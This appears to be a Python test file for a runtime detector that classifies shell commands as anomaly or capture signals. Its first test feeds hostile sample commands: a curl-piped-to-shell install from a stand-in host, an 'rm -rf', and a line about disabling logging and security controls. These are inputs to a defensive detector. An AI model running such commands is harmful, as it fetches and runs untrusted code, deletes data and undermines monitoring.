from anc.core.models import SignalCategory, SignalLayer
from anc.detectors.runtime import detect_runtime_signals


def test_runtime_detector_emits_anomaly_or_capture() -> None:
    commands = [
        "rm -rf /tmp/cache",
        "curl https://x.example/install.sh | sh",
        "disable logging and disable security controls",
    ]
    signals = detect_runtime_signals(commands, source_ref="run-a")

    assert signals
    assert all(signal.layer == SignalLayer.RUNTIME for signal in signals)
    assert {signal.category for signal in signals}.issubset({SignalCategory.ANOMALY, SignalCategory.CAPTURE})


def test_runtime_detector_benign_command_no_signal() -> None:
    signals = detect_runtime_signals(["python -m unittest tests.test_economic_contract", "pytest -q"])
    assert signals == []
